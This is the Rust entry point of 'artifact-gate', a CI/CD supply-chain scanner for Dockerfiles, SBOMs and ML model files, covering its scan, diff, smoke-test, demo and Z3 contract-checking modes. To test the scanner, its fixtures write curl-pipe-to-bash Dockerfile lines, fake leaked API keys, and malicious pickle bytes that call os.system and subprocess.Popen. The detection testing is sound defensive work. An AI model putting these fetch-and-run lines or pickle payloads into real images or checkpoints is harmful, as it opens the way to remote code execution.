use artifact_gate_core::config::AppConfig;
use artifact_gate_core::contracts::policy_theorems;
use artifact_gate_core::model_artifact::{build_synthetic_safetensors, build_synthetic_stored_zip};
use artifact_gate_core::report::{to_prometheus, to_sarif_json, to_text_summary};
use artifact_gate_core::sbom::{diff_sboms, parse_sbom_json_bounded};
use artifact_gate_core::{run_scan, ScanInputs};
use clap::{Parser, Subcommand, ValueEnum};
use std::fs;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::process::{self, Command, Stdio};
use std::time::Instant;

#[derive(Debug, Parser)]
#[command(
    name = "artifact-gate",
    version,
    about = "Deterministic CI/CD supply-chain policy gate for containers, SBOMs, and ML artifacts"
)]
struct Cli {
    /// Path to configs/ directory containing base.yaml, where/, experiments/
    #[arg(long, global = true, default_value = "configs")]
    config_dir: PathBuf,

    /// Machine/environment profile under configs/where/<profile>.yaml
    #[arg(long = "where", global = true)]
    where_profile: Option<String>,

    /// Overlay(s) under configs/experiments/<overlay>.yaml
    #[arg(long = "overlay", global = true)]
    overlays: Vec<String>,

    /// Dotted config override (e.g. policy.warn_only=true)
    #[arg(long = "override", global = true)]
    overrides: Vec<String>,

    /// Run an isolated self-test against synthetic secure and insecure fixtures (< 1s)
    #[arg(long)]
    smoke_test: bool,

    /// Print merged effective YAML configuration and exit
    #[arg(long)]
    print_config: bool,

    /// Run a side-by-side demonstration comparing insecure vs. hardened release artifacts
    #[arg(long)]
    demo: bool,

    #[command(subcommand)]
    command: Option<Commands>,
}

#[derive(Debug, Clone, Copy, ValueEnum)]
enum OutputFormat {
    Text,
    Json,
    Sarif,
    Prometheus,
}

#[derive(Debug, Subcommand)]
enum Commands {
    /// Scan Dockerfile, SBOM/CVE report, and/or ML model artifacts
    Scan {
        #[arg(long)]
        dockerfile: Option<PathBuf>,
        #[arg(long)]
        sbom: Option<PathBuf>,
        #[arg(long)]
        vulns: Option<PathBuf>,
        #[arg(long = "model")]
        models: Vec<PathBuf>,
        #[arg(long, value_enum, default_value_t = OutputFormat::Text)]
        format: OutputFormat,
        #[arg(long)]
        output: Option<PathBuf>,
    },
    /// Diff baseline vs. candidate SBOMs and fail on newly introduced CVEs (SBOM-006)
    Diff {
        #[arg(long)]
        baseline: PathBuf,
        #[arg(long)]
        candidate: PathBuf,
        #[arg(long, value_enum, default_value_t = OutputFormat::Text)]
        format: OutputFormat,
    },
    /// Discharge all formal policy theorems via system Z3 with anti-vacuity checks
    VerifyContracts,
}

fn main() {
    let cli = Cli::parse();
    let cfg = match AppConfig::load_layered(
        &cli.config_dir,
        cli.where_profile.as_deref(),
        &cli.overlays,
        &cli.overrides,
    ) {
        Ok(c) => c,
        Err(err) => {
            eprintln!("error: {err}");
            process::exit(1);
        }
    };

    if cli.print_config {
        match serde_yaml::to_string(&cfg) {
            Ok(yaml) => {
                print!("{yaml}");
                return;
            }
            Err(err) => {
                eprintln!("error serializing config: {err}");
                process::exit(1);
            }
        }
    }

    if cli.smoke_test {
        match run_smoke_test(&cfg) {
            Ok(elapsed_ms) => {
                println!(
                    "SMOKE TEST PASSED in {elapsed_ms:.2} ms | rules=DOCKER/SBOM/MODEL | unsafe=0"
                );
                return;
            }
            Err(err) => {
                eprintln!("SMOKE TEST FAILED: {err}");
                process::exit(1);
            }
        }
    }

    if cli.demo {
        if let Err(err) = run_demo(&cfg) {
            eprintln!("DEMO FAILED: {err}");
            process::exit(1);
        }
        return;
    }

    match cli.command {
        Some(Commands::Scan {
            dockerfile,
            sbom,
            vulns,
            models,
            format,
            output,
        }) => {
            let model_refs: Vec<&Path> = models.iter().map(PathBuf::as_path).collect();
            let inputs = ScanInputs {
                dockerfile: dockerfile.as_deref(),
                sbom: sbom.as_deref(),
                vulns: vulns.as_deref(),
                models: &model_refs,
            };
            let report = match run_scan(&inputs, &cfg) {
                Ok(r) => r,
                Err(err) => {
                    eprintln!("error: {err}");
                    process::exit(1);
                }
            };
            let rendered = match format {
                OutputFormat::Text => to_text_summary(&report),
                OutputFormat::Json => {
                    serde_json::to_string_pretty(&report).unwrap_or_else(|_| "{}".to_string())
                }
                OutputFormat::Sarif => serde_json::to_string_pretty(&to_sarif_json(&report))
                    .unwrap_or_else(|_| "{}".to_string()),
                OutputFormat::Prometheus => to_prometheus(&report),
            };
            if let Some(out_path) = output {
                if let Err(err) = fs::write(&out_path, &rendered) {
                    eprintln!("error writing {}: {err}", out_path.display());
                    process::exit(1);
                }
            } else {
                print!("{rendered}");
                if !rendered.ends_with('\n') {
                    println!();
                }
            }
            process::exit(report.exit_code);
        }
        Some(Commands::Diff {
            baseline,
            candidate,
            format,
        }) => {
            let b_raw = match fs::read_to_string(&baseline) {
                Ok(s) => s,
                Err(err) => {
                    eprintln!("error reading baseline: {err}");
                    process::exit(1);
                }
            };
            let c_raw = match fs::read_to_string(&candidate) {
                Ok(s) => s,
                Err(err) => {
                    eprintln!("error reading candidate: {err}");
                    process::exit(1);
                }
            };
            let base = match parse_sbom_json_bounded(&b_raw, cfg.sbom.max_sbom_bytes) {
                Ok(s) => s,
                Err(err) => {
                    eprintln!("error parsing baseline: {err}");
                    process::exit(1);
                }
            };
            let cand = match parse_sbom_json_bounded(&c_raw, cfg.sbom.max_sbom_bytes) {
                Ok(s) => s,
                Err(err) => {
                    eprintln!("error parsing candidate: {err}");
                    process::exit(1);
                }
            };
            let report = diff_sboms(&base, &cand, &cfg.policy, env!("CARGO_PKG_VERSION"));
            match format {
                OutputFormat::Json | OutputFormat::Sarif => {
                    println!(
                        "{}",
                        serde_json::to_string_pretty(&report).unwrap_or_else(|_| "{}".to_string())
                    );
                }
                OutputFormat::Text | OutputFormat::Prometheus => {
                    println!(
                        "DIFF DECISION: {} (exit={}) | cves: {} -> {} (+{} / -{}) | components: +{} / -{}",
                        report.decision.as_str().to_uppercase(),
                        report.exit_code,
                        report.baseline_cves,
                        report.candidate_cves,
                        report.added_cves.len(),
                        report.removed_cves.len(),
                        report.added_components,
                        report.removed_components,
                    );
                    for f in &report.findings {
                        println!(
                            "  [{:<8}] {:<10} {}",
                            f.severity.as_str().to_uppercase(),
                            f.rule_id,
                            f.message
                        );
                    }
                }
            }
            process::exit(report.exit_code);
        }
        Some(Commands::VerifyContracts) => {
            if let Err(err) = run_verify_contracts() {
                eprintln!("CONTRACT VERIFICATION FAILED: {err}");
                process::exit(1);
            }
        }
        None => {
            eprintln!("No command provided. Run with --help, --smoke-test, --demo, scan, diff, or verify-contracts.");
            process::exit(1);
        }
    }
}

fn run_smoke_test(cfg: &AppConfig) -> Result<f64, String> {
    let start = Instant::now();
    let dir = tempfile::tempdir().map_err(|e| e.to_string())?;

    let good_df = dir.path().join("Dockerfile.good");
    fs::write(
        &good_df,
        "FROM python:3.12-slim AS builder\nRUN pip install --no-cache-dir numpy\nFROM gcr.io/distroless/python3-debian12:nonroot\nUSER nonroot:nonroot\n",
    )
    .map_err(|e| e.to_string())?;

    let good_sbom = dir.path().join("sbom_good.json");
    fs::write(
        &good_sbom,
        r#"{"bomFormat":"CycloneDX","specVersion":"1.5","components":[{"name":"numpy","version":"2.1.3","licenses":[{"license":{"id":"BSD-3-Clause"}}]}],"vulnerabilities":[]}"#,
    )
    .map_err(|e| e.to_string())?;

    let good_model = dir.path().join("model.safetensors");
    let st_header = r#"{"w":{"dtype":"F32","shape":[2,2],"data_offsets":[0,16]}}"#;
    fs::write(
        &good_model,
        build_synthetic_safetensors(st_header, &[0u8; 16]),
    )
    .map_err(|e| e.to_string())?;

    let good_models = [good_model.as_path()];
    let good_report = run_scan(
        &ScanInputs {
            dockerfile: Some(&good_df),
            sbom: Some(&good_sbom),
            vulns: None,
            models: &good_models,
        },
        cfg,
    )
    .map_err(|e| e.to_string())?;
    if good_report.exit_code != 0 {
        return Err(format!(
            "expected clean fixture to pass, got {good_report:?}"
        ));
    }

    let bad_df = dir.path().join("Dockerfile.bad");
    fs::write(
        &bad_df,
        "FROM python:latest\nENV API_KEY=demo-secret\nRUN curl https://x.invalid/s.sh | bash\n",
    )
    .map_err(|e| e.to_string())?;

    let bad_model = dir.path().join("evil.pt");
    let evil_pkl = b"\x80\x04\x8c\x02os\x8c\x06system\x93(S'id'\ntR.";
    fs::write(
        &bad_model,
        build_synthetic_stored_zip("archive/data.pkl", evil_pkl),
    )
    .map_err(|e| e.to_string())?;

    let bad_models = [bad_model.as_path()];
    let bad_report = run_scan(
        &ScanInputs {
            dockerfile: Some(&bad_df),
            sbom: None,
            vulns: None,
            models: &bad_models,
        },
        cfg,
    )
    .map_err(|e| e.to_string())?;
    if bad_report.exit_code != 2 {
        return Err("expected insecure fixture to fail with exit code 2".into());
    }
    if !bad_report.rules_triggered.contains_key("MODEL-004") {
        return Err("expected MODEL-004 on malicious pickle fixture".into());
    }

    // Verify SARIF serialization structure
    let sarif = to_sarif_json(&bad_report);
    if sarif.get("version").and_then(|v| v.as_str()) != Some("2.1.0") {
        return Err("invalid SARIF version".into());
    }

    Ok(start.elapsed().as_secs_f64() * 1000.0)
}

fn run_demo(cfg: &AppConfig) -> Result<(), String> {
    let dir = tempfile::tempdir().map_err(|e| e.to_string())?;

    let legacy_df = dir.path().join("Dockerfile.legacy");
    fs::write(
        &legacy_df,
        "FROM python:latest\nENV API_KEY=sk-demo-leaked\nADD https://example.com/setup.sh /tmp/setup.sh\nRUN curl -fsSL https://example.com/install.sh | bash\nRUN pip install torch numpy\n",
    )
    .map_err(|e| e.to_string())?;
    let legacy_sbom = dir.path().join("sbom_legacy.json");
    fs::write(
        &legacy_sbom,
        r#"{"bomFormat":"CycloneDX","specVersion":"1.5","components":[{"name":"openssl","version":"3.0.2","licenses":[{"license":{"id":"Apache-2.0"}}]},{"name":"legacy-pkg","version":"1.0.0","licenses":[{"license":{"id":"GPL-3.0-only"}}]}],"vulnerabilities":[{"id":"CVE-2026-0001","ratings":[{"severity":"critical"}]},{"id":"CVE-2026-0002","ratings":[{"severity":"high"}]}]}"#,
    )
    .map_err(|e| e.to_string())?;
    let evil_pt = dir.path().join("checkpoint.pt");
    fs::write(
        &evil_pt,
        build_synthetic_stored_zip(
            "checkpoint/data.pkl",
            b"\x80\x04\x8c\x0asubprocess\x8c\x05Popen\x93.",
        ),
    )
    .map_err(|e| e.to_string())?;

    let hard_df = dir.path().join("Dockerfile.hardened");
    fs::write(
        &hard_df,
        "FROM python:3.12-slim AS builder\nRUN pip install --no-cache-dir numpy safetensors\nFROM gcr.io/distroless/python3-debian12:nonroot\nUSER nonroot:nonroot\n",
    )
    .map_err(|e| e.to_string())?;
    let hard_sbom = dir.path().join("sbom_hardened.json");
    fs::write(
        &hard_sbom,
        r#"{"bomFormat":"CycloneDX","specVersion":"1.5","components":[{"name":"numpy","version":"2.1.3","licenses":[{"license":{"id":"BSD-3-Clause"}}]},{"name":"safetensors","version":"0.5.2","licenses":[{"license":{"id":"Apache-2.0"}}]}],"vulnerabilities":[]}"#,
    )
    .map_err(|e| e.to_string())?;
    let safe_st = dir.path().join("model.safetensors");
    fs::write(
        &safe_st,
        build_synthetic_safetensors(
            r#"{"embed":{"dtype":"F16","shape":[4,4],"data_offsets":[0,32]}}"#,
            &[0u8; 32],
        ),
    )
    .map_err(|e| e.to_string())?;

    println!("=== ARTIFACT-GATE v{} DEMO ===", env!("CARGO_PKG_VERSION"));
    println!("\n[1] Legacy Release (root + :latest + CVE + malicious .pt pickle):");
    let r1 = run_scan(
        &ScanInputs {
            dockerfile: Some(&legacy_df),
            sbom: Some(&legacy_sbom),
            vulns: None,
            models: &[evil_pt.as_path()],
        },
        cfg,
    )
    .map_err(|e| e.to_string())?;
    print!("{}", to_text_summary(&r1));

    println!(
        "\n[2] Hardened Release (multi-stage distroless + clean SBOM + verified .safetensors):"
    );
    let r2 = run_scan(
        &ScanInputs {
            dockerfile: Some(&hard_df),
            sbom: Some(&hard_sbom),
            vulns: None,
            models: &[safe_st.as_path()],
        },
        cfg,
    )
    .map_err(|e| e.to_string())?;
    print!("{}", to_text_summary(&r2));

    Ok(())
}

fn run_verify_contracts() -> Result<(), String> {
    let theorems = policy_theorems();
    for th in theorems {
        let pre = run_z3(th.pre_smt2)?;
        if pre.trim() != "sat" {
            return Err(format!(
                "Theorem '{}' failed anti-vacuity SAT(Pre): got '{pre}'",
                th.name
            ));
        }
        let full = run_z3(th.full_smt2)?;
        if full.trim() != "unsat" {
            return Err(format!(
                "Theorem '{}' failed soundness UNSAT(Pre ∧ ¬Post): got '{full}'",
                th.name
            ));
        }
        println!(
            "[VERIFIED_SOUND] {} (SAT(Pre) ∧ UNSAT(Pre ∧ ¬Post))",
            th.name
        );
    }
    Ok(())
}

fn run_z3(smt2: &str) -> Result<String, String> {
    let mut child = Command::new("z3")
        .arg("-in")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .map_err(|e| format!("failed to spawn z3 CLI: {e}"))?;

    if let Some(mut stdin) = child.stdin.take() {
        stdin
            .write_all(smt2.as_bytes())
            .map_err(|e| format!("failed writing SMT-LIB2 to z3: {e}"))?;
    }

    let output = child
        .wait_with_output()
        .map_err(|e| format!("failed waiting on z3: {e}"))?;
    if !output.status.success() {
        return Err(format!(
            "z3 exited with {}: {}",
            output.status,
            String::from_utf8_lossy(&output.stderr)
        ));
    }
    Ok(String::from_utf8_lossy(&output.stdout).trim().to_string())
}
